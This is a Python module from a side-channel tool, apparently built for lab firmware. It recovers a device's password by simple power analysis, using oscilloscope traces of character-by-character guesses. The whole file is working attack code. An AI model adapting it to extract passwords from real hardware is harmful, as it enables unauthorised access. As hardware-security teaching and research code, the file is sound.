# MIT License - rfsnitch
# ---------------------------------------------------------------------------
# Copyright (c) [2026] by David Reguera Garcia aka Dreg
# Copyright (c) [2026] by SKAYARA aka Clara Contreras Nevares
# https://github.com/therealdreg/rfsnitch
# https://www.rootkit.es
# X @therealdreg
# dreg@rootkit.es
# ---------------------------------------------------------------------------
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
#
# The above copyright notice and this permission notice shall be included in all
# copies or substantial portions of the Software.
#
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.

"""SPA, simple power analysis, of a password check.

The target compares the attempt with its password one character at a time and stops at the
first wrong one, so each right character keeps the chip working a little longer and its trace
parts from the others later. For each position the attack sends a reference attempt with '~'
there, a character that is never in the password, then the 36 candidates a-z and 0-9, each M
times. Each capture is lined up with the first capture of the run, on the trigger pulse, and
the M captures of each attempt are averaged and high-passed, and low-passed too with --low-pass.
A candidate's score adds up how far its mean trace is from the reference's over 8 us: from the
trigger on at the first position, and at the next ones from where the previous position's
character left its reference. The best score is taken when it stands out by more than 5 standard
deviations of the other 35; when none does, M doubles. It ends when the target answers OK.

The functions before Spa need no scope or target, so they work on saved traces too.
"""
import argparse
import contextlib
import os
import signal
import time
from dataclasses import dataclass, replace

import numpy as np

from .autooffset import capture_traces, probe, say
from .cli import (CtrlC, add_low_pass_option, add_scope_options, check_save, defaults, failed,
                  scope_spec, write_npz)
from .errors import CaptureError, RfsnitchError, Stopped
from .scopes import Settings, open_scope
from .targets import PasswordTarget
from .targets.password import MAX_LENGTH
from .traces import Aligner, tick_width

ALPHABET = 'abcdefghijklmnopqrstuvwxyz0123456789'
REFERENCE = '~'
THRESHOLD = 5.0
MAX_AVERAGES = 256
SCORE_WINDOW = 8e-6         # seconds: the difference lasts about 6 us after the departure
# 28 us of trace at 500 MSa/s, the trigger 2 divisions from the left edge
SETTINGS = Settings(channel=1, coupling='DC', impedance=1e6, bandwidth_limit=20e6, probe=1.0,
                    volts_per_div=0.2, offset=0.0, time_per_div=2e-6, points=14000,
                    trigger_source='EXT', trigger_slope='rise', trigger_level=0.15,
                    trigger_delay=10e-6)


def departs(v, ref, others, width):
    """The first sample from which the moving average of |v - ref| over `width` samples stays,
    for `width` samples, above the other traces' mean plus 5 of their standard deviations: where
    the right candidate leaves the reference. None when it never does."""
    box = np.ones(width) / width
    e = np.convolve(np.abs(v - ref), box, 'same')
    m = np.array([np.convolve(np.abs(x - ref), box, 'same') for x in others])
    above = e > m.mean(0) + 5 * m.std(0)
    run = np.convolve(above, np.ones(width), 'valid') == width
    return int(np.argmax(run)) if run.any() else None


def scores(means, ref, start, stop):
    """For each mean trace, the sum of |mean - ref| over samples start to stop - 1."""
    return np.abs(np.asarray(means, float) - ref)[:, start:stop].sum(axis=1)


def stand_out(scores):
    """The index of the highest score, and by how many standard deviations of the others (ddof 1)
    it stands above their mean: inf when the others are all equal and it is above them, 0 when
    it is not above them."""
    s = np.asarray(scores, float)
    best = int(np.argmax(s))
    others = np.delete(s, best)
    spread, excess = float(others.std(ddof=1)), float(s[best] - others.mean())
    z = excess / spread if spread > 0 else (float('inf') if excess > 0 else 0.0)
    return best, z


@dataclass
class Position:
    chosen: str
    z: float
    averages: int
    start: int                  # the sample from which the scores are summed
    departs: int                # where the chosen trace leaves the reference; None: not found
    reference: np.ndarray       # its mean trace, volts
    candidates: np.ndarray      # the 36 mean traces in ALPHABET's order, volts


class Spa(Aligner):
    def __init__(self, scope, target, averages=1, raw=False, timeout=2.0, note=say,
                 stopping=None, low_pass=False):
        super().__init__(raw, low_pass)
        self.scope, self.target = scope, target
        self.averages, self.timeout, self.note = averages, timeout, note
        self.stopping = stopping    # asked between captures: True stops the run
        self.captures = 0

    def mean_trace(self, text, m, settled=True):
        """The mean of m captures of the attempt `text`, and the target's answer. Unless raw,
        each capture is lined up with the first capture of the run, and the mean goes through
        clean(). Unless `settled`, one capture is thrown away first. A capture after which the
        target sent more than its answer, or that does not line up, is done again."""
        answers, total, clipped = [], 0.0, 0
        lo, hi = self.scope.code_range()

        def fire():
            answers.append(self.target.attempt(text))

        def check(trace):
            nonlocal total, clipped
            self.target.check_quiet()
            volts, lag = self.line_up(trace)
            total = total + volts
            self.captures += 1
            self.keep(lag)
            clipped += int(((trace.codes <= lo) | (trace.codes >= hi)).sum())

        capture_traces(self.scope, fire, m, self.timeout, resync=self.target.resync,
                       note=self.note, settled=settled, stopping=self.stopping, check=check)
        if clipped:
            self.note(f'warning: {clipped} samples clipped with {text!r}: a larger volts per '
                      'division leaves room')
        return self.clean(total / m), answers[-1]

    def run(self, on_position=None):
        """Find the password. Returns it and its Positions; on_position(positions), when given,
        is called after each position."""
        found, m, positions = '', self.averages, []
        settled = False                     # the first capture after the settings goes
        began = time.perf_counter()
        while len(found) < MAX_LENGTH:
            t0 = time.perf_counter()
            ref, _ = self.mean_trace(found + REFERENCE, m, settled)
            settled = True
            if not positions:
                start = max(0, round(self.trigger_index))
            elif positions[-1].departs is None:
                start = positions[-1].start
            else:
                start = positions[-1].departs
            stop = min(self.points, start + round(SCORE_WINDOW / self.sample_interval))
            means, answers = [], []
            for c in ALPHABET:
                v, answer = self.mean_trace(found + c, m)
                means.append(v)
                answers.append(answer)
            best, z = stand_out(scores(means, ref, start, stop))
            self.note(f'position {len(found)}: {ALPHABET[best]!r} at {z:.1f} sigma, M = {m}, '
                      f'{time.perf_counter() - t0:.0f} s')
            if not z > THRESHOLD:
                if 2 * m > MAX_AVERAGES:
                    raise CaptureError(f'no character stands out at position {len(found)}, even '
                                       f'with M = {m}')
                m *= 2
                n = (len(ALPHABET) + 1) * m
                eta = n * (time.perf_counter() - began) / self.captures
                eta = f'{eta:.0f} s' if eta < 120 else f'{eta / 60:.0f} min'
                self.note(f'no character stands out at position {len(found)}: again with M = {m}, '
                          f'{n} captures, about {eta}')
                continue
            others = [x[start:] for i, x in enumerate(means) if i != best]
            where = departs(means[best][start:], ref[start:], others,
                            tick_width(self.sample_interval))
            positions.append(Position(ALPHABET[best], z, m, start,
                                      None if where is None else where + start, ref,
                                      np.array(means)))
            found += ALPHABET[best]
            if on_position:
                on_position(positions)
            if answers[best] == 'OK':
                return found, positions
        raise CaptureError(f'the target did not answer OK after {MAX_LENGTH} characters: this '
                           f'tool reads passwords of up to {MAX_LENGTH} characters')


def save(path, spa, positions, settings):
    """Each position's mean traces and results, for plotting. The file holds password,
    alphabet, sample_rate (samples per second), trigger_index, volts_per_div, offset (volts),
    coupling and probe (the probe factor), aligned and high_passed (False with --raw),
    low_passed (True with --low-pass), lags (the samples each capture after the first moved to
    line up with it) and, one entry per position, chosen, z, averages, start, departs (-1 where
    not found), reference (the reference attempt's mean trace, volts) and candidates (the 36 mean
    traces in alphabet's order, volts)."""
    write_npz(path, password=''.join(p.chosen for p in positions), alphabet=ALPHABET,
              sample_rate=float(round(1.0 / spa.sample_interval)),
              trigger_index=spa.trigger_index, volts_per_div=settings.volts_per_div,
              offset=settings.offset, coupling=settings.coupling, probe=settings.probe,
              aligned=not spa.raw, high_passed=not spa.raw, low_passed=spa.low_passed,
              lags=np.array(spa.lags, float),
              chosen=np.array([p.chosen for p in positions]),
              z=np.array([p.z for p in positions]),
              averages=np.array([p.averages for p in positions]),
              start=np.array([p.start for p in positions]),
              departs=np.array([-1 if p.departs is None else p.departs for p in positions]),
              reference=np.array([p.reference for p in positions], np.float32),
              candidates=np.array([p.candidates for p in positions], np.float32))


def main(argv=None):
    p = argparse.ArgumentParser(description='Find the password of the target firmware by SPA.')
    p.add_argument('--port', required=True,
                   help='the serial port of the target: COM5, /dev/ttyUSB0, '
                        '/dev/cu.usbserial-XXXX')
    p.add_argument('--averages', type=int, default=1, metavar='M',
                   help='captures averaged per attempt to start with, 1 to 256 (default 1); M '
                        'doubles when no character stands out')
    p.add_argument('--raw', action='store_true',
                   help='average the captures as they come, with no alignment and no 0.5 MHz '
                        'high-pass')
    add_low_pass_option(p)
    add_scope_options(p, SETTINGS)
    p.add_argument('--save', metavar='FILE',
                   help='write the mean traces of each position to this .npz file, a new one')
    a = p.parse_args(argv)
    if not 1 <= a.averages <= MAX_AVERAGES:
        p.error(f'--averages: 1 to {MAX_AVERAGES}')
    if a.raw and a.low_pass:
        p.error('--raw and --low-pass: one or the other')
    first = defaults(p, a, SETTINGS)
    if a.save:
        check_save(p, a)
    ctrl_c, saved = CtrlC(), []
    old_handler = signal.signal(signal.SIGINT, ctrl_c)
    scope = target = spa = None
    try:
        scope = open_scope(scope_spec(a.scope), timeout=10.0)
        target = PasswordTarget(a.port)
        target.reset()
        target.attempt(REFERENCE)
        if a.offset is None:
            settings, _ = probe(scope, first, lambda: target.attempt(REFERENCE),
                                resync=target.resync, stopping=ctrl_c.stopping,
                                check=lambda trace: target.check_quiet())
        else:
            settings = replace(first, offset=a.offset)
        scope.configure(settings)
        spa = Spa(scope, target, a.averages, a.raw, stopping=ctrl_c.stopping,
                  low_pass=a.low_pass)

        def on_position(positions):
            if a.save:
                save(a.save, spa, positions, settings)
                saved.append(len(positions))

        t0 = time.perf_counter()
        password, _ = spa.run(on_position)
        print(f'password: {password}')
        print(f'{spa.captures} captures in {time.perf_counter() - t0:.0f} s')
        return 0
    except (Stopped, KeyboardInterrupt):
        print('stopped')
        return 130
    except (ImportError, RfsnitchError, ValueError, OSError) as e:
        return failed('spa', e)
    finally:
        if spa is not None and spa.lags:
            print(spa.moved())
        if target is not None:
            target.close()
        if scope is not None:
            scope.close()
        if a.save and not saved:
            with contextlib.suppress(OSError):
                os.remove(a.save)           # the empty file made above
        signal.signal(signal.SIGINT, old_handler)
